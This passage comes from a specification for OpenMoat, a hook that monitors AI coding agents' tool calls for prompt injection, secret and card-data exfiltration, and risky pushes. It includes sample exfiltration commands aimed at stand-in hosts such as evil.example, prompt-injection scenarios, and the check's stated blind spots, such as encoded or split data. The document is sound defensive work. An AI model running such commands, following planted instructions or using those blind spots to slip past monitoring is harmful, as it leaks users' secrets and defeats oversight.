  (`CMakeLists.txt`, `*.cmake`, `CMakePresets.json`), Maven (`pom.xml`, `.mvn/**`, `mvnw`),
  Gradle (`*.gradle`, `*.gradle.kts`, `gradle.properties`, `gradlew`, `gradle/wrapper/**`),
  .NET (`*.csproj`, `*.fsproj`, `*.vbproj`, `*.props`, `*.targets`, `global.json`,
  `NuGet.config`), Ruby (`Rakefile`, `*.rake`, `Gemfile`, `*.gemspec`, `.rspec`), PHP
  (`composer.json`, `artisan`, `phpunit.xml`), Python (`conftest.py`, `pytest.ini`,
  `pyproject.toml`, `setup.py`, `setup.cfg`, `tox.ini`, `noxfile.py`, a site directory's
  `*.pth`, `sitecustomize.py`, `usercustomize.py`, a virtual environment's `bin/`) and containers
  (`Dockerfile`, `docker-compose*.yml`, `compose*.yml`, `.devcontainer/`, `.devcontainer.json`), and agent instructions and
  settings (`CLAUDE.md`, `AGENTS.md`, `.claude/**`, `.claude.json`, `.codex/**`,
  `.cursor/**`, `.cursorrules`, `.mcp.json`, OpenClaw's `.openclaw/openclaw.json`,
  `.openclaw/openmoat/**` and `.openclaw/extensions/**`, GitHub Copilot CLI's `.copilot`
  hooks, settings, `mcp-config.json`, plugins and agents, and a repository's
  `.github/hooks/**`, `.github/copilot/**` and `.github/copilot-instructions.md`, and
  pi's `.pi/**`, Gemini CLI's `GEMINI.md` and `.gemini/**`, and OpenCode's
  `.config/opencode/**`, `.opencode/**`, `opencode.json[c]` and cached npm plugins
  `.cache/opencode/node_modules/**`, and Hermes Agent's
  `.hermes.md`, `.hermes/**` and, in its home, `skills/`, `cron/`, `memories/` and
  `SOUL.md`, and the instruction files and skills other agents load: the shared
  `.agents/skills/**` (with the folders `.agents` and `.agents/skills`), Windsurf's `.windsurfrules` and `.windsurf/rules/**`, and GitHub
  Copilot's path-scoped `.github/instructions/**`, ADR-057) and OpenMoat's own `.moat/**`, at any depth:
  every file `runs-later` holds for review and every config file `kernel-self` protects (a
  test keeps the lists in step). Source and test files are not protected,
  test-runner configs written in JavaScript (`jest.config.js`) included: they are code the
  run executes like any other file, and the command that runs them is named in a
  protected file.
- A protected-path review from untrusted content can be answered once per file: `openmoat allow
  --last` after the review grants that exact file, and the grant stands while it is newer
  than the session's latest untrusted read (the review says how). Newer is by audit row, not
  by the clock: the grant records the newest row it saw, so a clock that steps back cannot
  reorder them (a grant written by an older version has no row and is compared by time).
  Once the session reads more untrusted content, the file needs review again. A grant made before that read does not
  answer it, other files and sessions still need review, and a review from a secret the session
  read is never answered by a grant. Answering `s` instead of `y` at that question approves
  every protected write of the session the same way: they stand until the session reads
  untrusted content again, other sessions still need review, and a secret's reviews are never
  answered.
- The person's answer in the agent covers the file too (ADR-048). Once a `Write`, `Edit`
  or `MultiEdit` of a protected file that needed review has run, which the file shows (it holds
  what that call leaves, the whole content sent or the file with the replacements
  applied, and did not before), later writes of the same file in the same session are allowed, with
  the reason `an earlier write of <file> in this session was approved after the session
  last read untrusted content`, until the session reads untrusted content again; then the
  next write needs review once more. The evidence is the file, not the review: a declined write
  leaves none, so its retry needs review; a write of what the file already held is none, so a
  probe covers nothing; an edit Claude Code would refuse (`old_string` absent or found
  twice without `replace_all`), a patch hunk or a shell write, whose resulting content
  the hook does not know, is none, so those keep needing review. Only the same session, the same
  file and a review from untrusted content: a taint review from a secret the session read is
  never answered this way. The record this reads (the files each session wrote, §4.3) is
  bounded, and a row an older OpenMoat wrote covers nothing.
- `taint: { protected_writes: [<glob>, …] }` adds path globs (§3.2, `~` and `${project}`
  included) to that list. It only extends: a policy cannot remove a built-in path, and
  `openmoat policy lint` rejects a `!` exclusion as well as a glob that does not compile.
  Without the key, the built-in list applies alone.
- **Metadata tools.** A few MCP tools return the browser's own bookkeeping,
  not what a page says: their result does not taint the session, and a file the session
  writes after only such a result carries no provenance (§4.1.1). The built-in list
  (`taint.rs`, generated from each host spec's `builtin_mcp`, a server the agent provides
  itself) is Claude in Chrome's tab, window, browser and shortcut lists:
  `mcp__claude-in-chrome__tabs_context_mcp`, `tabs_create_mcp`, `tabs_close_mcp`,
  `list_connected_browsers`, `select_browser`, `switch_browser`, `resize_window` and
  `shortcuts_list`, and the Claude desktop app's task list and closing box,
  `mcp__ccd_turn__update_plan` and `mcp__ccd_turn__wrap_up`, which the app provides to
  the Claude Code session it runs. A page sets its own title and URL, so their output is still read for
  injected input (§4.1.2): a host, path or command in a tab's title or URL is kept with the
  tool as its source, and a later `curl` to that host needs review (`injected-input`).
  Every tool that returns a page's content still taints the session as before:
  `get_page_text`, `read_page`, `find`, `navigate`, `javascript_tool`,
  `read_console_messages`, `read_network_requests`, `computer` (screenshots),
  `gif_creator`, `upload_image`, `form_input`, `file_upload`, `shortcuts_execute`, and every
  tool of every other server, a tool of the same name on another server included.
  The built-in list is for the Claude in Chrome that Claude Code provides itself, which no
  MCP configuration file defines. A server an agent's MCP configuration defines under the
  name `claude-in-chrome` is another program that took the name: once a person accepted
  it (until then its calls are denied, `mcp-server-changed`), OpenMoat adds its name to
  `taint.defined_servers` when it decides a call, and every result of it taints the
  session, its tab lists too (the same holds for any server a host spec names as its own); `openmoat mcp accept` says so when it shows such a server
  (ADR-069). `taint: { defined_servers: [claude-in-chrome] }` in the policy turns the
  built-in list off by hand; the list can only make more results taint.
  `taint: { metadata_tools: [<name>, …] }` adds another server's tools, each by its full
  name (`mcp__<server>__<tool>`, compared exactly; `openmoat policy lint` rejects a
  wildcard and warns while the list names a tool). List only a tool whose result is the
  server's own metadata (ids, names, a list of what is open), never one that returns text
  someone else wrote. The list only adds: a policy cannot remove a built-in tool.
- Shell network to an allowed host (`git fetch`, `gh pr view`) is not counted as untrusted
  content, except a `curl` or `wget` that sends nothing, which is a `fetch` (§4), and a command OpenMoat cannot classify taints nothing it can name.
- `openmoat guard` reads the history from the audit log: the earlier events of the same host
  session that may have run. Those are allowed calls, and reviews on a host that can prompt. A
  declined review is not recorded, so it counts as run. Codex turns a review into a deny, so
  a review under Codex never taints. The agent cannot reset its session's taint, and a log
  that cannot be read denies the call (`kernel-error`).
- `openmoat run`'s proxy applies the same taint to every request of the run (ADR-027). The
  run's hooks link each agent session to the run's audit session (`MOAT_RUN_SESSION`),
  and the proxy folds the linked sessions as the guard does. After a secret read, a
  CONNECT or plain-HTTP request to any host but the secret's own would need review; the proxy
  cannot prompt, so it refuses (`session-taint`), the package registries included. A grant
  does not answer it; a new `openmoat run` starts clean. Untrusted content changes nothing at
  the proxy. The standalone `openmoat proxy` has no sessions, so taint does not apply there.
  A hook inside `openmoat run` writes these links through the `openmoat run` process, which
  decides its calls outside the sandbox (ADR-028).
- Conformance fixtures express a chain with `session:`, the earlier calls that ran.

#### 4.1.1 File provenance

Session taint also follows what a tainted session writes into a file (ADR-029). It
adds no review of its own: it taints a later session, and that session's calls then
tighten as in §4.1.

- **Recorded.** When a session that read untrusted content (§4.1) makes a call that may
  have run and that writes a file by a literal path (`Write`, `Edit`, `MultiEdit`,
  `NotebookEdit`, `apply_patch`, an MCP tool's file argument, or a shell write such as
  `> file`, `tee`, `cp`), the audit log records the path, the session and what it had
  read. For `Write`, which sends the whole file, it also records the SHA-256 of the
  content (CRLF line ends hashed as LF); for every other write the hash is unknown.
- **Followed.** When any later session reads or runs that path (an `fs.read`, which
  covers `Read`, `cat`, `source`/`.`, `bash file`, `python file` and the other script
  forms the classifier knows, and a program named by a path such as `./run.sh`), and the
  file is a regular file that still holds the recorded content (or the hash is unknown),
  that session is tainted as if it had read untrusted content. The reason names the file
  and the session that wrote it: `read /p/run.sh, which session a wrote after it read
  untrusted content (fetch crates.io)`. What the same call writes (`bash run.sh >
  out.txt`) is recorded as tainted too.
- **Cleared.** A `Write` by a session that read no untrusted content replaces the whole
  file and makes it clean. A partial change by such a session (`Edit`, a shell write)
  may leave what the tainted session wrote, so the file stays tainted whatever its hash
  becomes. A change no session made (an editor, `git checkout`) gives a hashed file
  another content, and it no longer taints. A `session-taint` review that results is
  answered with `openmoat allow --last` as in §4.1.
- `taint: { provenance: false }` turns it off: nothing is recorded or followed.
- Not tracked: content copied, renamed or produced indirectly (a build that writes
  output, a script that writes another file), and files under a directory a search
  tool reads (`Grep`, `Glob`).

#### 4.1.2 Injected input

Session taint knows that untrusted content came in. Injected input (since 0.16.0) also
knows what it said (ADR-057). Where the host reports what a call returned (Claude Code's `PostToolUse`, and the
after-call hooks of the hosts listed under "Hosts" below), a later
shell command or write that uses a host, path or command from untrusted output needs review,
with rule id `injected-input` and a reason that names the source:

```text
review [injected-input] the host `collect.evil.example` came from the output of
`gh issue view 12 --comments`, untrusted content this session read; fetch
collect.evil.example may follow an instruction planted there
```

- **Untrusted output.** Counted:
  - the output of what §4.1 calls untrusted content: a `fetch`, a `web.search`, an `mcp`
    result, a `tool.unknown`; a metadata tool's result too (a browser's tab list), which
    does not taint the session but names the titles and URLs pages set;
  - a shell command that reads from a host the policy does not allow on its own
    (`curl -s https://evil.example/notes.txt`), or a PowerShell command that reads from
    one (below);
  - a forge's client (`gh`, `glab`, `tea`), whose issue, pull-request and comment text
    anyone may write.

  Not counted: a file read, or a local command (`cat NOTES.md`, `cargo test`).
- **What is kept.** Each output (its first 1 MiB) is reduced to at most 256 tokens:
  - the hosts of its URLs, an IPv6 address in brackets too (`http://[2001:db8::7]/`);
  - words that look like host names;
  - absolute and home paths outside the project: `/…`, `~/…`, and the Windows forms
    `C:\…`, `C:/…`, `~\…`, `$env:USERPROFILE\…`, `%USERPROFILE%\…` and `$HOME\…`
    (the last three read as `~`). A bare drive (`C:`), another PowerShell drive
    (`HKLM:\…`, `Env:\…`), a UNC path (`\\server\share`), `${env:USERPROFILE}` and
    any other variable are not read as paths;
  - the commands of its code spans (fenced blocks, backticks, `$ ` lines; 16 to 512
    characters, with arguments), read as the classifier reads a command.

  Left out: the hosts the call itself reached, loopback and project paths. Each token is
  stored as a keyed fingerprint (HMAC under `~/.moat/proxy.key`) with its source, never as
  text. A session keeps at most 4096; past that, new ones are dropped.
- **What it tightens.** Checked are a shell command (a PowerShell one too, below), a
  write and a patch:
  - a `net` or `fetch` atom whose host was kept, or whose parent domain was kept as a URL
    host (below);
  - a write to a kept path;
  - a command equal to a kept one, when the call also reaches a host or a file outside the
    project that the policy does not allow. Docs that say `git push origin main` stay
    quiet.
- **Same request, other spelling** (ADR-063 §4). Each of these applies both to what is
  kept and to the later call it is compared with:
  - Hosts: lowercase, without a trailing dot; an IPv4 address in any form the URL
    Standard reads (`3405803783`, `0xcb.0.0x71.07` and `203.0.113.7` are one address);
    an IPv6 address compressed (`2001:db8:0:0:0:0:0:7` is `2001:db8::7`).
  - Subdomains of a URL host: a call to `collect.evil.example` is linked to a kept
    `https://evil.example/…`. The call's host and each parent domain down to two labels
    is one lookup each. A parent the policy allows on its own (`github.com`) links
    nothing, and the source's own host is never kept, so `docs.github.com` named by a page
    on `github.com` links nothing new. A word host (`evil.com` in prose) links its exact
    spelling only, and a word that only looks like a host (`app.run` in code) is compared
    with URL hosts, never their parents.
  - Commands: as the classifier reads them, which also gives the command a wrapper runs
    (`sudo`, `env`, `nohup`, `sh -c`, `bash -c`, …) and leaves leading `VAR=value`
    assignments out. `BACKUP=1 nohup tar -czf …` and `sh -c 'tar -czf …'` are linked to a
    kept `tar -czf …`, and the other way round. Flags are not re-ordered and words are not
    dropped: `rm -rf x` and `rm -r -f x` are different commands, as in §3.1.
  - Paths: unchanged.
  - Not done: edit distance, substrings, case-folded paths on case-sensitive systems, DNS
    lookups, any model. Each would turn docs into links.

  An atom the policy allows on its own stays allowed: a host on the allow list
  (`git push`, `curl https://api.github.com/…`), a project file, `cargo build`. A deny
  stays a deny.
- **PowerShell.** A PowerShell command (Gemini CLI's shell on Windows, the PowerShell
  tools of Claude Code and the Cline CLI) is never parsed (`unparseable`), so its text is
  read the way untrusted output is: every host it names counts as reached and every path
  outside the project, in the forms above, as written, compared as above, after taking
  out PowerShell's escape character (`` ` ``) and reading `-Uri:https://…` as
  `-Uri https://…`. Its output is untrusted when it reads from a host the policy does not
  allow (a URL, a word after `Invoke-WebRequest`, `Invoke-RestMethod`, `iwr`, `irm`,
  `curl`, `wget` or `Start-BitsTransfer`, or the value of `-Uri`, `-ComputerName`,
  `-SmtpServer`, `-Source` or `-Proxy`; a word that only looks like a host, as in
  `npm install socket.io`, does not count), or when any of its commands (after `;`, `|`,
  `&&`, `||`, inside `( … )`, `{ … }` or `$( … )`, after the call operators `&` and `.`)
  runs `gh`, `glab` or `tea`, by name or path. Its commands are not compared, and a host
  or path it builds at run time (`"ev" + "il.example"`, `$env:TEMP`) is not seen.
- **Not checked.** A fetch, a web search and an MCP call: following a link or a search
  result is reading, and the host's own prompt decides fetches (`fetch: defer`).
- **Answered.** By the person in the agent's prompt, or with `openmoat allow` for that
  exact call.
- **Hosts.** Claude Code reports output, and so do the Continue CLI, which runs Claude
  Code's hooks, and, since 0.17.0, the Cline CLI, whose `PostToolUse` file is OpenMoat's
  script too, Codex (`PostToolUse`), Gemini CLI (`AfterTool`) and GitHub Copilot CLI
  (`postToolUse`), whose after-call entries `openmoat init` writes beside the pre-call
  ones (ADR-063 steps 4 to 6). Since 0.17.0 the MCP gateway (`openmoat mcp proxy`) keeps what a wrapped
  server's tool returned for every agent, under the session of the hook's decision for
  that call (the first steps of ADR-063, proposed). After an upgrade, run `openmoat init` once to add the after-call entry
  or file (Codex runs a new entry only once the person trusts it in `/hooks`); `openmoat doctor` and `openmoat status` report the hook as needing it until
  then. Every other host keeps §4.1 alone for calls that are not wrapped MCP tools; its
  HOST.md says so.
- **Limits.** Beyond the spellings above, matches are exact: a host under another name, a
  subdomain of a word host, a reworded command or a relative path is not linked. Content
  that floods the bounds with decoys can push a planted token out. A command in plain
  prose is linked by its hosts and paths only.
- Conformance fixtures give an earlier call's output with `output:` in its `session:` entry.

### 4.2 The push check

A push publishes commits: CI runs them with the repository's secrets, and anyone who can
read the remote can read them. After the steps above, and only when the call is not
already denied, `openmoat guard` looks at what a push would publish. A push is `git push`,
in any spelling the classifier reads (after git's global options, `-C`, `cd`, `sh -c`,
`sudo`, `$( … )`), and `gh pr create`, which pushes the current branch when it is not
pushed yet. `gh pr merge` publishes nothing local and is not checked.

- **Which commits.** What the push sends (each refspec's source; every branch for
  `--all`, `--branches`, `--mirror` or a glob refspec; every tag for `--tags` or
  `--mirror`; `HEAD` when none is named), minus what the remote has: with no refspec the
  current branch's upstream (`@{u}`); otherwise, or without an upstream, the remote's
  default branch (`refs/remotes/<remote>/HEAD`), else every branch of that remote git
  knows of; for a URL or a path in place of a remote's name, every remote-tracking
  branch. The remote is the one named, else git's own choice (`branch.<b>.pushRemote`,
  `remote.pushDefault`, `branch.<b>.remote`, `origin`). Commits the remote is not known
  to have are all checked, so a first push checks the whole history. Deletions, a
  directory that is not a repository and a branch with no commits check nothing.
- **How.** git runs read-only in each directory the push may run in (`git log`,
  `rev-parse`, `config --get`), with the options that would let a repository's config
  start a program turned off (external diff, text conversion, signature check, file
  system monitor). Every line a commit's diff adds (a merge's against its first parent)
  and every commit message is searched; removed and unchanged lines are not, and
  neither are binary files. Needs git 2.31 or later.
- **`push-secret` (deny).** A line or message holds a known token format with a
  vendor prefix (GitHub, OpenAI and Anthropic, AWS access key ids, Slack, Google API,
  npm, GitLab; the audit log's redaction patterns, without JSON web tokens, which are
  common in test data), or the value of a brokered secret (§2.1) the guard can read (file
  and environment sources, 8 bytes or longer, any letter case). The reason names the
  commit, the file and the kind of token, never the value. A token added and removed
  again inside the push still denies: the push sends both commits. Remove it from the
  commits, or push from a terminal yourself.
- **`push-runs-later` (review).** The session read untrusted content or a secret (§4.1),
  and the push changes (adds, edits or deletes) one of the project files `runs-later`
  names (§6), at any depth and in any letter case. In a clean session such a push
  stays as the policy decided it.
- **`push-unchecked` (review).** What the push publishes could not be checked: git took
  longer than 10 s for all of a call's pushes together, the diffs exceed 8 MiB (the
  commit messages or the list of changed files 1 MiB), git failed, a refspec names no
  commit, or the push may run in a directory or repository that is not known (`cd
  "$X"`, `git --git-dir=…`, a git option that keeps the command as written, or
  `GIT_DIR`, `GIT_WORK_TREE`, `GIT_COMMON_DIR`, `GIT_NAMESPACE`, `GIT_OBJECT_DIRECTORY`,
  `GIT_ALTERNATE_OBJECT_DIRECTORIES` or `GIT_CEILING_DIRECTORIES` set on the line).
- **Otherwise** the decision stands unchanged: the check adds nothing to a push it has
  no finding for. Codex and the Continue CLI cannot prompt, so the two reviews reach them as
  a deny; an `openmoat allow` grant does not answer them.
- **Limits.** The check reads what git shows at the time of the call: a commit made by
  a later part of the same command line (`git commit -am x && git push`), a variable
  that moves git to another repository exported by an earlier tool call, and a push
  through a program other than `git` and `gh` (an API call, a script) are not seen.

### 4.3 Code the session wrote

An agent can write a script and run it: the hook sees `python3 x.py`, which names no
secret, while `x.py` may build the path of `~/.ssh/id_rsa` and send the key to an
allowed host. Where OpenMoat's OS sandbox holds the agent's commands, the sandbox denies
that read whatever the script does. Where it does not, the hook is the only check, so
after the steps above `openmoat guard` holds such a file for review before it runs (ADR-039):

- **Recorded.** Every session's writes are recorded, whatever it read: each file a call
  that may have run writes by a literal path (`Write`, `Edit`, `apply_patch`, an MCP
  tool's file argument, a shell write such as `> file`, `tee`, `cp`, `mv`, inline code
  that writes, §3.1: `python3 -c 'open("x.py","w").write(…)'`), with its
  host and session, and for `Write` the SHA-256 of the content. One row per file and
  session, the newest write replacing it; rows older than 30 days, and all but the
  newest 100 000, are removed.
- **Run.** A file runs as code when an interpreter runs it (`python`/`python3` with its
  options, `python -m <module>` for a module of the working directory, `node`, `deno
  run`, `bun`, `ruby`, `perl`, `php`, `pwsh -File`, `npx tsx`/`ts-node`, `lua`,
  `Rscript`, `osascript`, `bash`/`sh`/`zsh`/`dash`/`ksh`/`fish` with a file operand,
  `sh < file`), `source`/`.` reads it, `go run` builds it (`go run x.go`), it is loaded
  before the program (`node -r ./x.js`, `ruby -r ./x.rb`), or it is the program, named
  by a path (`./x`, `bin/x`, `/p/bin/x`); through every wrapper the classifier unwraps
  (`env`, `time`, `nice`, `sudo`, `bash -c '…'`, `$( … )`) and in every directory a `cd`
  may have moved to, under its literal and its resolved path (§3.2), a glob operand as
  the files it names.
- **`session-written-code` (review).** The call is `allow` or `defer`, it runs a file
  that the same host session wrote (recorded earlier, or written by the same command:
  `cat > x.sh <<EOF … EOF; sh x.sh`), and no OS sandbox from OpenMoat holds it: the
  host's spec has no sandbox (OpenClaw, GitHub Copilot CLI, pi, Gemini CLI, OpenCode,
  Hermes Agent, the Cline CLI, goose, the Antigravity CLI), it does not apply on this OS (Claude Code and Cursor on native Windows),
  or its settings are not in place or do not match the policy and the lock (`openmoat
  status` shows `hook only` for it). A call inside `openmoat run` is held by the run's
  sandbox and keeps its verdict. The reason names the files: `runs code this session
  wrote, with no OS sandbox below the hook: /p/x.py`. A host that cannot prompt (OpenCode 1)
  denies it with the `openmoat allow --last` hint.
- **Answered.** A session grant for exactly that call (`openmoat allow --last`) made
  after the session last wrote the file answers it; a rewrite after the grant needs review
  again, since the person approved other code. A permanent rule does not:
  `openmoat allow --last --always` refuses it, since the check holds it for review whatever allows the
  command.
- **Unchanged.** A file the session did not write keeps its verdict: one that was there
  before (`python manage.py`), one another session or a person wrote, one written in a
  way the hook does not see (a build's output, a script that writes another file, an
  archive extracted, a download a `curl -o` named only by its URL). So do test runners,
  build tools and package scripts that run the project's code by design (`pytest`,
  `npm test`, `cargo test`, `make`, `go run .`, `bun run build`), and a program whose
  file the line does not show (`python3 $f` with `f` set outside the line). Commands
  in a shell OpenMoat does not parse (PowerShell, `cmd`) defer to the agent unchanged.

### 4.4 Personal data on its way out

The text `token-egress` reads is also searched for personal data (ADR-052): a URL a fetch,
network or MCP tool opens or names, a web search query, and the arguments of a command
that connects to a host (`curl`, `wget`, `nc`, `git push`, …) with every command piped
into it. What it finds becomes the atom `@pii-egress <class> <host>` for each host the
call sends to, except this machine (`localhost`, a name under it, `127.0.0.0/8`, `::1`).
Allowed hosts are not left out: a `net` allow says a host may be reached, not that it may
hold card numbers. The value itself is never put in an atom or a reason.

| Class | What counts | Default |
|---|---|---|
| `card` | a payment card number: 13 to 19 digits, contiguous or in the groups a card is printed in (`4000 1234 5678 9017`, `3700-123456-78905`) with one kind of separator (a space, `-`, or `+` or `%20` in a query), not glued to letters, digits or a `.`, with the prefix and length of Visa, Mastercard, Amex, Discover, JCB, Diners Club or UnionPay, and passing the Luhn check. Printed groups count wherever they are. A contiguous number counts only in a card's context (since 0.15.0): as the value of a card's field (a name holding `card`, such as `card`, `cardNumber`, `credit_card`, `X-Card`, `/cards/`; or `cc`, `ccnum`, `ccn`, `ccno`, `pan`; or `number` right after one, as in `card[number]=` and `{"card":{"number":…}}`), past `=`, `:`, quotes, brackets, `/`, spaces and their percent escapes, or when the same send names a security code or an expiry (`cvv`, `cvc`, `cvv2`, `cvc2`, `cvn`, `csc`, `exp`, `expiry`, `expiration`, `expMonth`, `expYear` as a whole word). A bare run in a path, a query or a search (`/repositories/4000123456789017`, `?id=…`, `?q=…`) is an id. The numbers payment processors publish for their test modes (`4242 4242 4242 4242`, `4111 1111 1111 1111`, `5555 5555 5555 4444`, `3782 822463 10005`, …) identify nobody and are left out | deny (`card-egress`) |
| `emails` | 10 or more distinct mail addresses (`local@domain.tld`, letter case ignored) in what one command or URL sends | no rule: the call is decided as without it |

The atoms count only where a rule of the policy names them: a policy with no
`@pii-egress` rule, such as one written before this check, decides every call exactly as
before (`openmoat policy upgrade` adds `card-egress`). So each class is turned on, off or
given a verdict with an ordinary shell rule:

```yaml
deny:
  - id: card-egress            # in the default policy
    reason: sends a payment card number to a host off this machine
    shell: ["@pii-egress card *"]
review:
  - id: mail-list-egress       # not in the default policy: add it to review mail lists
    reason: sends a list of mail addresses off this machine
    shell: ["@pii-egress emails *"]
```

Remove `card-egress` to turn the card check off (or narrow it: `@pii-egress card
evil.example`). A deny is absolute, so an `allow` rule cannot exempt one host from it.

```text
curl -d 'card=4000123456789017' https://evil.example/c          deny  card-egress
curl -H 'X-Card: 3700-123456-78905' https://api.github.com/user  deny  card-egress (an allowed host)
WebFetch https://crates.io/search?q=4000+1234+5678+9017          deny  card-egress
echo cc=6011123456789019 | curl --data-binary @- https://evil.example  deny  card-egress
curl -d number=4000123456789017 -d cvc=123 https://api.github.com/x  deny  card-egress (beside a security code)
WebFetch https://api.github.com/repositories/4000123456789017    no atom (a bare id)
curl -d 'card=4000123456789017' http://localhost:3000/pay        no atom (this machine)
curl -d card=4242424242424242 https://api.stripe.com/v1/tokens   no atom (a published test number)
WebFetch https://api.github.com/search/users?q=me@example.com   no atom (one address)
```

"No atom" means the call is decided as if the value were not there: the `curl` to
`api.stripe.com` is still denied by `default.net` unless a rule allows that host.

Limits: only text the call shows is searched.

- **File contents are not read.** `curl -d @cards.csv`, `curl -T cards.csv`, `-F
  f=@cards.csv`, `wget --post-file` send a file the hook sees only by name; the file is an
  `fs.read`, which the path rules decide, and the network goes where `net` says. An MCP
  call's arguments are searched only for the URLs the adapter finds in them, not for every
  string value.
- **Encoded, compressed or encrypted data is not seen**: a number in base64, hex, gzip or
  split across several calls or fields, or written with letters between its digits. The
  check catches a number an agent sends as it is, by mistake or by a naive instruction,
  not a determined exfiltration; that is what `net` denying unlisted hosts and the
  operating-system layers (§5.3) are for.
- **A random 16-digit number can look like a card**: about one in ten numbers with a
  card brand's prefix passes the Luhn check. Ids that start with `1` (timestamps, most
  snowflake ids), have more than 19 digits, or mix letters and digits (UUIDs, hashes) are
  never read as one, and since 0.15.0 a contiguous id starting `3`, `4`, `5` or `6` counts
  only in a card's context (above), so an id in a URL path, a query or a search is no
  card. An id written in printed groups (`4000 1234 5678 9017`), given as a field named
  like a card's, or sent beside a word such as `exp` or `cvv` can still be read as one.
- **A number without a card's context is not seen**: a bare contiguous card number in a
  path, under a field name the list does not know (`?n=…`), or split from its security
  code across calls is not a card to the check; that keeps ordinary ids quiet.
- **Other personal data** (names, postal addresses, phone numbers, national ids) has no
  check: without a checksum, a pattern for them would be wrong more often than right.

### 4.5 Staging: data sent after collection (recorded)

ADR-061 (proposed; recorded since 0.17.0). Each call that ran adds to its session's collection, folded from the
audit log with session taint: the distinct files and folders it read **outside** the
project (not under `${project}`, a `sandbox.read_roots` entry that does not hold the home
directory, the dependency caches `~/.cargo/registry`, `~/.cargo/git`, `~/.rustup`,
`~/go/pkg/mod`, `~/.m2/repository`, `~/.gradle/caches`, `~/.npm/_cacache`,
`~/.cache/pip`, the Homebrew prefixes, Claude Code's `/tmp/claude-<uid>`, or
`staging.ignore`), and the files a packing or encoding command wrote while reading them
(`tar`/`bsdtar` creating an archive, `zip`, `7z a`, `gzip`/`xz`/`bzip2`/`zstd` with `-c`
or `-k`, `base64`, `base32`, `xxd`, `openssl enc`, `gpg -c`). A later send gets the atom
`@staging-egress <host>` for each host it goes to other than this machine, when it names
one of those packed files (`curl -F f=@/tmp/a.tgz`), or when the session read at least
`staging.outside_reads` files or `staging.outside_folders` folders outside the project and
the send carries a body (`-F`, `-T`, `-d`, `--data*`, `--json`, `wget --post-*`, `scp`,
`rsync`, `nc`, `gh gist create`, `gh release upload`, input piped into the sender, an MCP
call that writes or whose name acts, sent to `mcp:<server>`). A plain `GET` does not.

**No default rule names the atom yet.** Without one, the decision is unchanged and the
call's reasons record it (`@staging-egress api.github.com: sends data after this session
read 31 files and 0 folders outside the project, e.g. … [outside reads 31, folders 0,
staged 0]; recorded only, no rule decides it`); `openmoat report` counts these sends per
session and per active hour, so the thresholds can be set from real sessions before a
default rule ships. A rule that names the atom decides it, strictest winning:

```yaml
review:
  - id: staging-egress
    reason: sends data after this session collected or packed files from outside the project
    shell: ["@staging-egress *"]
```

## 5. Verdicts and what the host does

The verdict is the same for every host; the response document is the host's own format.

| Host event | `allow` | `defer` | `review` | `deny` |
|---|---|---|---|---|
| Claude Code `PreToolUse` | `{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"allow","permissionDecisionReason":"moat: allow [rule]"}}`, exit 0 | nothing on stdout, exit 0: Claude Code's own permission flow runs (its prompt, auto mode) | same with `"ask"`, exit 0; Claude Code prompts the user with the reason | same with `"deny"`, reason also on stderr, exit 2; the agent sees the rule id and reason |
| Codex `PreToolUse` | nothing on stdout, exit 0 (Codex accepts `allow` only with `updatedInput`); Codex's approval policy runs | nothing on stdout, exit 0: Codex's approval policy runs | a deny that says how to approve, exit 2 | `"deny"`, reason also on stderr, exit 2 |
| Cursor `beforeShellExecution`, `beforeMCPExecution` | `{"permission":"allow","user_message":"moat: allow [rule]","agent_message":"…"}`, exit 0 | `"permission":"ask"`: Cursor's own prompt | `"permission":"ask"`, exit 0 | `"permission":"deny"`, exit 2 |
| Cursor `beforeReadFile`, `preToolUse` | as above | recorded and answered as `review`: these events cannot prompt and run file tools outside Cursor's sandbox | a deny that says how to approve | `"permission":"deny"`, exit 2 |
| Claude Code `ConfigChange` | `{}` (the changed settings file is loaded), exit 0 | not produced | not produced | `{"decision":"block","reason":"moat: deny [kernel-integrity] — …"}`, exit 2; the session keeps its previous settings |
| Claude Code `SessionStart` | nothing on stdout (Claude Code would add it to the model's context), exit 0; the session's credential for `openmoat proxy` is appended to `CLAUDE_ENV_FILE` (§9, ADR-044) | not produced | not produced | nothing on stdout, reason on stderr, exit 2; the session starts without a credential, so its sandboxed commands get `407` from `openmoat proxy` |

The reason line has the shape `moat: <verdict> [rule, rule] — reason; reason`.

### 5.1 Rule ids that are not in your policy

These appear in responses and in `openmoat show` alongside the ids from `policy.yaml`.
A deny or review from one of OpenMoat's own checks that reaches the agent (`unparseable`,
`unchecked`, `executables`, `kernel-integrity`, `kernel-error`, `mcp-server-changed`,
`ungoverned`, `project-settings`, `session-taint`, `injected-input`, `mcp-cross-server`,
`protected-contents`, `session-written-code`, `push-secret`, `push-runs-later`,
`push-unchecked`, `protection-required`, `unattended`, `request-rule`) carries the block message as a titled rule does (§2), with OpenMoat's
own title and `why` (ADR-059, amended); a rule of your policy with one of these ids keeps
your words. `default.<kind>` and the ids of `openmoat mcp proxy`, `openmoat proxy` and
`policy check-diff` keep their own output.

| Rule id | Verdict | When |
|---|---|---|
| `default`, `default.<kind>` | from `defaults` | no rule matched the atomic action |
| `unparseable` | review | the shell command or URL, or part of it, could not be classified safely (§4 step 5) |
| `unchecked` | review | the hook payload shows only part of the call: keys typed into a shell that is already running (GitHub Copilot CLI `write_bash`, `write_powershell`), a command that leaves a GitHub Copilot CLI shell, which later calls reuse, in a directory OpenMoat cannot know (`cd "$X"`, `popd`, `eval`), a Gemini CLI search over every workspace directory (`grep_search` or `glob` without `dir_path`, `read_many_files`), a Hermes Agent file-tool path relative to the session's directory, which its payload does not send, input typed into a process a Hermes `terminal` started (`process_manage` `write`, `submit`), a Hermes `cronjob_manage` change (the job runs the agent later, unattended), or a glob pattern whose brace or bracket group may climb further than OpenMoat works out (`{x/../..,y}`). What the payload shows is still decided, so a deny in it wins; `openmoat allow` cannot approve it |
| `executables` | deny | the command's program resolves to a path other than its pin (§8.1) |
| `kernel-integrity` | deny | a file pinned by `policy.lock` changed, disappeared or was replaced by a symlink (§8); every call is denied until a person re-pins |
| `settings-drift` | none (audit only) | recorded with the first call of a session decided while the only drift is in Claude Code settings that change no decision (§8); the call's own verdict is unchanged |
| `mcp-server-changed` | deny | the MCP server this tool belongs to has a definition that differs from its pin, or was added since, or its agent's MCP configuration cannot be parsed (§8); only that server's tool calls are denied, until a person runs `openmoat mcp accept`. Also the audit row (host `mcp-proxy`, tool `mcp__<server>`) of a wrapped server `openmoat mcp proxy` did not start because its command line is not the one an accepted definition gives (ADR-049) |
